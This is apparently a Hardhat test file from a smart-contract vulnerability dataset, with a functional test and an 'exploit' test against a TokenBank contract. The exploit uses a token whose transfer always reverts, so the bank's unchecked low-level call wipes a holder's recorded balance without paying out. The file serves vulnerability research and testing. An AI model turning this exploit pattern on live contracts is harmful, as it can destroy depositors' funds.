const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers } = require("hardhat");

const bankJsonPath = path.join(
  __dirname,
  "../../artifacts/contracts/dataset/unchecked_low_level_calls/0x39cfd754c85023648bf003bea2dd498c5612abfa.sol/TokenBank.json"
);
const goodJsonPath = path.join(
  __dirname,
  "../../artifacts/contracts/llm/0x39cfd754c85023648bf003bea2dd498c5612abfa_attack.sol/GoodToken.json"
);

async function deployFromJson(jsonPath, signer) {
  const json = JSON.parse(fs.readFileSync(jsonPath));
  const F = await ethers.getContractFactory(json.abi, json.bytecode, signer);
  const c = await F.deploy();
  await c.waitForDeployment();
  return c;
}

describe("unchecked_low_level_calls 0x39cfd754 TokenBank", function () {
  it("functional check", async function () {
    const [owner, holder] = await ethers.getSigners();

    const bank = await deployFromJson(bankJsonPath, owner);
    await (await bank.initTokenBank()).wait();

    // Fund the bank with real tokens.
    const token = await deployFromJson(goodJsonPath, owner);
    const bankAddr = await bank.getAddress();
    await (await token.transfer(bankAddr, 1000)).wait();

    // Holder deposits ether ( > MinDeposit = 1 ether ).
    const depositAmount = ethers.parseEther("2");
    await (await bank.connect(holder).Deposit({ value: depositAmount })).wait();
    expect(await bank.Holders(holder.address)).to.equal(depositAmount);

    // Owner distributes tokens to the holder; honest token transfer succeeds.
    const holderBefore = await token.balanceOf(holder.address);
    await (
      await bank.WitdrawTokenToHolder(holder.address, await token.getAddress(), 100)
    ).wait();

    expect(await token.balanceOf(holder.address)).to.equal(holderBefore + 100n);
    expect(await bank.Holders(holder.address)).to.equal(0n);
  });

  it("exploit", async function () {
    const [owner, holder] = await ethers.getSigners();

    const bank = await deployFromJson(bankJsonPath, owner);
    await (await bank.initTokenBank()).wait();

    // Deploy the malicious token whose transfer() always reverts.
    const attJson = JSON.parse(
      fs.readFileSync(
        path.join(
          __dirname,
          "../../artifacts/contracts/llm/0x39cfd754c85023648bf003bea2dd498c5612abfa_attack.sol/Attacker.json"
        )
      )
    );
    const AttF = await ethers.getContractFactory(attJson.abi, attJson.bytecode, owner);
    const attacker = await AttF.deploy();
    await attacker.waitForDeployment();

    // Honest holder deposits real ether.
    const depositAmount = ethers.parseEther("2");
    await (await bank.connect(holder).Deposit({ value: depositAmount })).wait();
    expect(await bank.Holders(holder.address)).to.equal(depositAmount);

    // Trigger the token withdrawal against the reverting token.
    // Because the low-level call return value is NOT checked, this tx does NOT
    // revert on the vulnerable contract even though the transfer failed.
    let reverted = false;
    try {
      await (
        await bank.WitdrawTokenToHolder(
          holder.address,
          await attacker.getAddress(),
          100
        )
      ).wait();
    } catch (e) {
      reverted = true;
    }

    // Vulnerable behaviour: no revert, yet the holder's bookkeeping was wiped
    // (claim zeroed) while nothing of value was delivered -> funds lost.
    expect(reverted).to.equal(false);
    expect(await bank.Holders(holder.address)).to.equal(0n);
  });
});
